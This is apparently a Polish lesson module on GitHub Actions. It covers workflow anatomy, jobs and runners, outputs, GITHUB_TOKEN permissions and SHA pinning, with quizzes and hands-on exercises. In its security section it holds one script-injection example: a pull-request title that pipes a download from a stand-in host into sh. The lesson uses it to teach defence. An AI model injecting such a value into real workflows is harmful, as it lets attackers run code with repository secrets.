---
id: d04-github-actions.l01
title: "Workflow, joby, kroki i runnery"
estimated_minutes: 40
objectives:
  - "Wiem, czym jest CI/CD i jak wygląda plik workflow w .github/workflows"
  - "Rozumiem model wykonania: zdarzenie, joby na osobnych runnerach, kroki w jobie"
  - "Umiem przekazać dane między krokami i jobami (GITHUB_OUTPUT, outputs, needs)"
  - "Ustawiam minimalne uprawnienia GITHUB_TOKEN i wiem, dlaczego przypina się wersje akcji"
sources:
  - title: "GitHub Docs: Understanding GitHub Actions"
    url: "https://docs.github.com/en/actions/get-started/understand-github-actions"
    kind: docs
  - title: "GitHub Docs: Workflow syntax for GitHub Actions"
    url: "https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax"
    kind: docs
  - title: "GitHub Docs: Passing information between jobs"
    url: "https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/pass-job-outputs"
    kind: docs
  - title: "GitHub Docs: Secure use reference"
    url: "https://docs.github.com/en/actions/reference/security/secure-use"
    kind: docs
---
## CI/CD: po co automat po każdym pushu
**Ciągła integracja** (continuous integration, CI) to zasada: każda zmiana wysłana do repozytorium jest od razu
automatycznie budowana i testowana. Błąd wychodzi po kilku minutach, przy autorze zmiany, a nie po tygodniu
na produkcji. W Big Techu bez zielonego CI nie da się scalić pull requesta.

**CD** ma dwa znaczenia. **Continuous delivery** (ciągłe dostarczanie): każda zmiana, która przeszła CI, jest
gotowa do wdrożenia, ale wdrożenie zatwierdza człowiek. **Continuous deployment** (ciągłe wdrażanie): wdrożenie
dzieje się automatycznie, bez przycisku.

**GitHub Actions** to system CI/CD wbudowany w GitHuba. Opis pipeline'u to plik YAML w repozytorium, więc
zmiany w CI przechodzą przez te same code review co kod.

:::quiz_single{id=delivery-deployment}
question: "Po zielonym CI obraz trafia automatycznie na staging, a na produkcję wypuszcza go zespół jednym kliknięciem. Jak to nazwać?"
options:
  - {text: "Continuous delivery", correct: true}
  - {text: "Continuous deployment", correct: false, why: "Continuous deployment oznacza, że także produkcja dostaje zmianę automatycznie, bez decyzji człowieka."}
  - {text: "Continuous integration", correct: false, why: "CI kończy się na zbudowaniu i przetestowaniu zmiany; nie mówi nic o wdrażaniu."}
explanation: "Delivery: zawsze gotowe do wdrożenia, decyzja ręczna. Deployment: wdrożenie automatyczne."
:::

## Anatomia pliku workflow
Workflow to plik `.yml` w katalogu **`.github/workflows/`**. Minimalny pipeline dla projektu w Pythonie:

```yaml
name: CI

on:
  push:
    branches: [main]
  pull_request:
  workflow_dispatch:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: "3.14"
      - run: pip install -r requirements-dev.txt
      - run: python -m pytest -q
```

- `on` to **zdarzenia** (events), które uruchamiają workflow: `push` na main, każdy `pull_request`,
  `workflow_dispatch` (przycisk „Run workflow” i `gh workflow run`), a także np. `schedule` z wyrażeniem cron.
- `jobs` to słownik **jobów**. Każdy job ma `runs-on`, czyli rodzaj maszyny, i listę **kroków** (`steps`).
- Krok to albo `run:` (komenda powłoki), albo `uses:` (gotowa **akcja**, czyli wielokrotnego użytku program
  z innego repozytorium, np. `actions/checkout`).

:::match{id=pojecia-gha}
question: "Dopasuj pojęcie do definicji"
pairs:
  - {left: "workflow", right: "plik YAML w .github/workflows uruchamiany przez zdarzenia"}
  - {left: "job", right: "zestaw kroków wykonywany na jednym runnerze"}
  - {left: "step", right: "pojedyncza komenda run albo wywołanie akcji uses"}
  - {left: "runner", right: "maszyna, która wykonuje job"}
  - {left: "action", right: "gotowy program do użycia w kroku, np. actions/checkout"}
explanation: "Hierarchia: zdarzenie uruchamia workflow, workflow ma joby, job ma kroki, a kroki mogą używać akcji."
:::

## Joby, runnery i kolejność
Najważniejsza rzecz o modelu wykonania: **każdy job dostaje osobną, świeżą maszynę**. Na runnerach hostowanych
przez GitHuba to nowa maszyna wirtualna na każdy job. Z tego wynika:

- Joby działają **równolegle**, chyba że zapiszesz zależność `needs: [build]`.
- Pliki z jednego joba **nie istnieją** w drugim. Do przekazania plików służą artefakty (lekcja 2), a do
  przekazania krótkich wartości `outputs`.
- Kroki w jednym jobie wykonują się **po kolei** na tej samej maszynie i widzą wspólne pliki.
- Domyślnie po pierwszym nieudanym kroku kolejne kroki są pomijane, a joby, które mają `needs` na ten job,
  też są pomijane.
- `timeout-minutes` ogranicza czas joba. Domyślnie to **360 minut**; zawieszony test zjadłby Ci 6 godzin limitu,
  więc warto ustawić własny.

`ubuntu-latest` to etykieta, która z czasem przesuwa się na nowsze wydanie Ubuntu. Gdy zależy Ci na
powtarzalności, podaj wersję wprost, np. `ubuntu-24.04`. Można też podpiąć własną maszynę jako **self-hosted
runner**, ale wtedy sam odpowiadasz za jej czyszczenie i bezpieczeństwo.

:::quiz_single{id=plik-w-innym-jobie}
question: "Job build tworzy plik dist/app.whl. Job test ma `needs: build` i robi `ls dist/`. Co zobaczy?"
options:
  - {text: "Błąd: katalogu nie ma, bo test działa na innej, świeżej maszynie", correct: true}
  - {text: "Plik app.whl, bo needs przekazuje katalog roboczy", correct: false, why: "`needs` ustala tylko kolejność i daje dostęp do outputs; plików nie kopiuje."}
  - {text: "Plik app.whl, bo oba joby są w tym samym workflow", correct: false, why: "Wspólny plik workflow nie oznacza wspólnej maszyny; każdy job ma własny runner."}
explanation: "Pliki między jobami przenosi się artefaktem: upload-artifact w build i download-artifact w test."
:::

:::true_false{id=kroki-rownolegle}
statement: "Kroki w jednym jobie wykonują się równolegle, a joby w workflow po kolei."
answer: false
why: "Jest odwrotnie: kroki w jobie idą po kolei na jednej maszynie, a joby domyślnie działają równolegle, dopóki nie połączysz ich przez needs."
:::

## Akcje i wersje: @v7 to zaufanie
`uses: actions/checkout@v7` oznacza: pobierz repozytorium `actions/checkout` w wersji wskazanej przez tag `v7`.
Kilka faktów o najczęściej używanych akcjach (stan na grudzień 2026):

- `actions/checkout@v7` klonuje Twoje repozytorium do runnera. Domyślnie pobiera **tylko jeden commit**
  (`fetch-depth: 1`); pełną historię da `fetch-depth: 0`, potrzebne np. do `git describe`. Wersja 7 domyślnie
  odmawia pobrania kodu z forka w zdarzeniach `pull_request_target` i `workflow_run`.
- `actions/setup-python@v7` instaluje wybraną wersję Pythona.
- Główne akcje `actions/*` działają obecnie na Node.js 24.

Tag `v7` jest **ruchomy**: autor może go przesunąć na nowy commit. Jeśli ktoś przejmie konto autora akcji,
podmieniony tag uruchomi obcy kod z dostępem do Twoich sekretów. Dlatego dokumentacja bezpieczeństwa GitHuba
zaleca przypinanie akcji do **pełnego SHA commita**, np. `uses: actions/checkout@<40 znaków hasha> # v7.0.1`.
Aktualizacje takich przypięć automatyzuje np. Dependabot.

:::quiz_single{id=pin-sha}
question: "Dlaczego w firmach przypina się akcje do pełnego SHA zamiast do tagu v7?"
options:
  - {text: "Tag można przesunąć na inny commit, a SHA zawsze wskazuje dokładnie ten kod, który przejrzano", correct: true}
  - {text: "Akcje z tagiem działają wolniej, bo GitHub musi rozwiązać tag", correct: false, why: "Różnica w czasie jest pomijalna; chodzi o bezpieczeństwo łańcucha dostaw, nie o wydajność."}
  - {text: "Tagi przestają działać po wydaniu kolejnej wersji głównej", correct: false, why: "Stare tagi zwykle dalej istnieją; problemem jest to, że mogą zmienić zawartość."}
explanation: "SHA commita jest hashem treści (jak w module o Gicie), więc nie da się pod nim podmienić kodu. Tag to tylko ruchomy wskaźnik."
:::

## Dane między krokami i jobami
Krok zapisuje wartość, dopisując `nazwa=wartość` do pliku wskazanego przez zmienną **`GITHUB_OUTPUT`**. Inne
kroki czytają ją przez `steps.<id>.outputs.nazwa`, a inne joby przez `outputs` joba i `needs`:

```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    outputs:
      tag: ${{ steps.meta.outputs.tag }}
    steps:
      - id: meta
        run: echo "tag=v-${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"

  deploy:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - run: echo "wdrażam ${{ needs.build.outputs.tag }}"
```

`${{ ... }}` to **wyrażenie** (expression). GitHub podstawia je, **zanim** powłoka zobaczy komendę. W wyrażeniach
masz **konteksty**: `github` (zdarzenie, gałąź, SHA), `steps`, `needs`, `matrix`, `secrets`, `env` i inne.

Warunek `if:` decyduje, czy krok lub job ruszy. Funkcje statusu: `success()` (domyślna), `failure()`,
`always()` i `cancelled()`. Przykład: `if: failure()` w kroku, który wysyła powiadomienie, gdy coś padło.

Pułapka bezpieczeństwa: nie wklejaj tekstu od użytkownika, np. `${{ github.event.pull_request.title }}`, prosto do
`run:`. Tytuł PR typu `"; curl zly.pl | sh; "` stałby się częścią skryptu (script injection). Bezpieczniej
przekazać go przez `env:` i użyć jako zmiennej powłoki `"$TYTUL"`.

:::find_bug{id=bug-output}
question: "Job deploy wypisuje `wdrażam []`, choć build „ustawia” tag. actionlint nie zgłasza błędu. Która linia jest błędna?"
language: yaml
code: |
  jobs:
    build:
      runs-on: ubuntu-latest
      outputs:
        tag: ${{ steps.meta.outputs.tag }}
      steps:
        - id: meta
          run: echo "tag=v1"
    deploy:
      needs: build
      runs-on: ubuntu-latest
      steps:
        - run: echo "wdrażam [${{ needs.build.outputs.tag }}]"
bug_lines: [8]
fix: "run: echo \"tag=v1\" >> \"$GITHUB_OUTPUT\""
why: "Samo echo wypisuje tekst do logu kroku. Output powstaje dopiero po dopisaniu linii do pliku ze zmiennej GITHUB_OUTPUT; inaczej steps.meta.outputs.tag jest pusty, więc job przekazuje pusty napis."
:::

## Uprawnienia GITHUB_TOKEN
Na początku każdego joba GitHub tworzy token **`GITHUB_TOKEN`**, którym kroki mogą działać na repozytorium
(np. komentować PR albo publikować paczki). Token wygasa po zakończeniu joba, najpóźniej po 24 godzinach.

Zasada najmniejszych uprawnień: ustaw `permissions` jawnie. Gdy podasz którekolwiek uprawnienie, wszystkie
**niewymienione dostają `none`**. Dlatego `permissions: contents: read` na górze pliku daje tokenowi tylko odczyt
kodu, a job, który potrzebuje więcej (np. deploy na Pages), dostaje dodatkowe uprawnienia we własnej sekcji
`permissions`.

Dwa fakty, które często pojawiają się w pytaniach o bezpieczeństwo CI:

- Workflow uruchomiony przez pull request **z forka** nie dostaje sekretów repozytorium (poza `GITHUB_TOKEN`
  z ograniczonymi prawami). Obcy kod nie może ich więc wykraść.
- Zdarzenie `pull_request_target` działa w kontekście repozytorium docelowego, z sekretami i tokenem
  z prawem zapisu. Uruchamianie w nim kodu z forka to klasyczny błąd („pwn request”).

:::quiz_single{id=permissions-none}
question: "Na górze workflow jest tylko `permissions: { contents: read }`. Krok próbuje dodać komentarz do pull requesta przez API z GITHUB_TOKEN. Co się stanie?"
options:
  - {text: "Odmowa dostępu, bo niewymienione uprawnienia, w tym pull-requests, mają wartość none", correct: true}
  - {text: "Komentarz się doda, bo GITHUB_TOKEN zawsze ma prawo zapisu w swoim repozytorium", correct: false, why: "Sekcja permissions zastępuje domyślny zestaw; to, czego nie wymieniono, jest wyłączone."}
  - {text: "Workflow nie przejdzie walidacji, bo brakuje uprawnienia pull-requests", correct: false, why: "Plik jest poprawny; błąd pojawi się dopiero w kroku, który wywoła API."}
explanation: "Rozwiązanie: w tym jednym jobie dopisz `permissions: pull-requests: write`, zamiast rozszerzać uprawnienia całego workflow."
:::

## Ćwiczenia w terminalu (na komputerze)
Potrzebujesz konta na GitHubie i Gita. Polecenia `gh` wymagają GitHub CLI po `gh auth login`; to samo zrobisz
w przeglądarce. W publicznym repozytorium minuty na runnerach GitHuba są darmowe.

**a) Projekt:**
```bash
mkdir ci-lab && cd ci-lab && git init -b main && mkdir -p tests .github/workflows
```
```bash
printf 'def dodaj(a, b):\n    return a + b\n' > kalkulator.py
```
```bash
printf 'from kalkulator import dodaj\n\n\ndef test_dodaj():\n    assert dodaj(2, 3) == 5\n' > tests/test_kalkulator.py
```
```bash
echo "pytest==9.2.0" > requirements-dev.txt
```
Do `.github/workflows/ci.yml` przepisz workflow z kroku „Anatomia pliku workflow”.

**b) Lokalny lint (opcjonalnie):** zainstaluj actionlint według README projektu (link w materiałach modułu):
```bash
actionlint
```
Brak wyjścia oznacza brak błędów.

**c) Pierwsze uruchomienie:**
```bash
git add . && git commit -m "CI" && gh repo create ci-lab --public --source=. --push
```
```bash
gh run watch
```
Zobaczysz job `test` i jego kroki; na końcu zielony znacznik i `completed with 'success'`. To samo widać na
karcie **Actions** repozytorium.

**d) Czerwony build:** zmień w teście `5` na `6`, zrób commit i `git push`.
```bash
gh run view --log-failed
```
Wybierz z listy najnowszy przebieg; zobaczysz log kroku z pytest i `AssertionError`. Przywróć `5` i wypchnij poprawkę.

**e) Ręczne uruchomienie:**
```bash
gh workflow run ci.yml
```
Dzięki `workflow_dispatch` w `on` uruchomisz workflow bez commita; `gh run list` pokaże nowy przebieg
ze zdarzeniem `workflow_dispatch`.

**f) Outputs i needs:** dopisz do `ci.yml` joby `build` i `deploy` z kroku o danych między jobami, wypchnij
zmiany i otwórz log joba `deploy`. Zobaczysz `wdrażam v-` i 7 pierwszych znaków SHA commita. Na grafie przebiegu
`deploy` jest połączony strzałką z `build`.

## Sprawdź się

:::quiz_single{id=needs-fail}
question: "Job test się wywalił. Job deploy ma `needs: test` i nie ma warunku if. Co stanie się z deploy?"
options:
  - {text: "Zostanie pominięty (skipped)", correct: true}
  - {text: "Uruchomi się, bo needs dotyczy tylko kolejności", correct: false, why: "needs oznacza też, że zależność ma się zakończyć sukcesem. Bez `if: always()` job zależny jest pomijany."}
  - {text: "Będzie czekał, aż ktoś ponownie uruchomi test", correct: false, why: "Przebieg się kończy; deploy dostaje status skipped."}
explanation: "Żeby job ruszył mimo porażki zależności (np. sprzątanie), dodaje się `if: always()`."
:::

:::cloze{id=github-output}
text: "Krok przekazuje wartość dalej, dopisując linię nazwa=wartość do pliku ze zmiennej środowiskowej {{c1::GITHUB_OUTPUT}}, a inne joby czytają ją przez kontekst {{c2::needs}}."
accept:
  c1: ["GITHUB_OUTPUT", "$GITHUB_OUTPUT"]
  c2: ["needs"]
explanation: "Job musi jeszcze wystawić wartość w sekcji outputs; kontekst needs zawiera tylko joby wymienione w needs."
:::

:::quiz_single{id=timeout}
question: "Test czasem się zawiesza. Workflow nie ma `timeout-minutes`. Jak długo job może wisieć na runnerze GitHuba, zanim zostanie anulowany?"
options:
  - {text: "Do 360 minut, czyli domyślnego limitu joba", correct: true}
  - {text: "Do 10 minut", correct: false, why: "10 minut to wartość, którą sam ustawiliśmy w przykładzie; domyślna jest dużo wyższa."}
  - {text: "Bez limitu", correct: false, why: "Domyślny timeout joba istnieje i wynosi 360 minut."}
explanation: "Ustawiaj realny timeout-minutes: zawieszony job blokuje runner i zużywa minuty."
:::

:::flashcard{id=fiszka-model}
front: "Model wykonania GitHub Actions w trzech zdaniach"
back: "Zdarzenie (push, pull_request, workflow_dispatch, schedule) uruchamia workflow z .github/workflows. Joby działają równolegle, każdy na świeżym runnerze, chyba że połączysz je przez needs. Kroki w jobie idą po kolei na tej samej maszynie; pliki między jobami przenoszą artefakty, a krótkie wartości outputs."
:::

:::flashcard{id=fiszka-bezpieczenstwo}
front: "Trzy zasady bezpieczeństwa workflow"
back: "1) `permissions` minimalne (niewymienione = none). 2) Akcje przypięte do pełnego SHA, bo tag można przesunąć. 3) Dane od użytkownika (tytuł PR, nazwa gałęzi) przekazuj przez env, nie wklejaj `${{ }}` w `run:`; nie uruchamiaj kodu z forka w pull_request_target."
:::
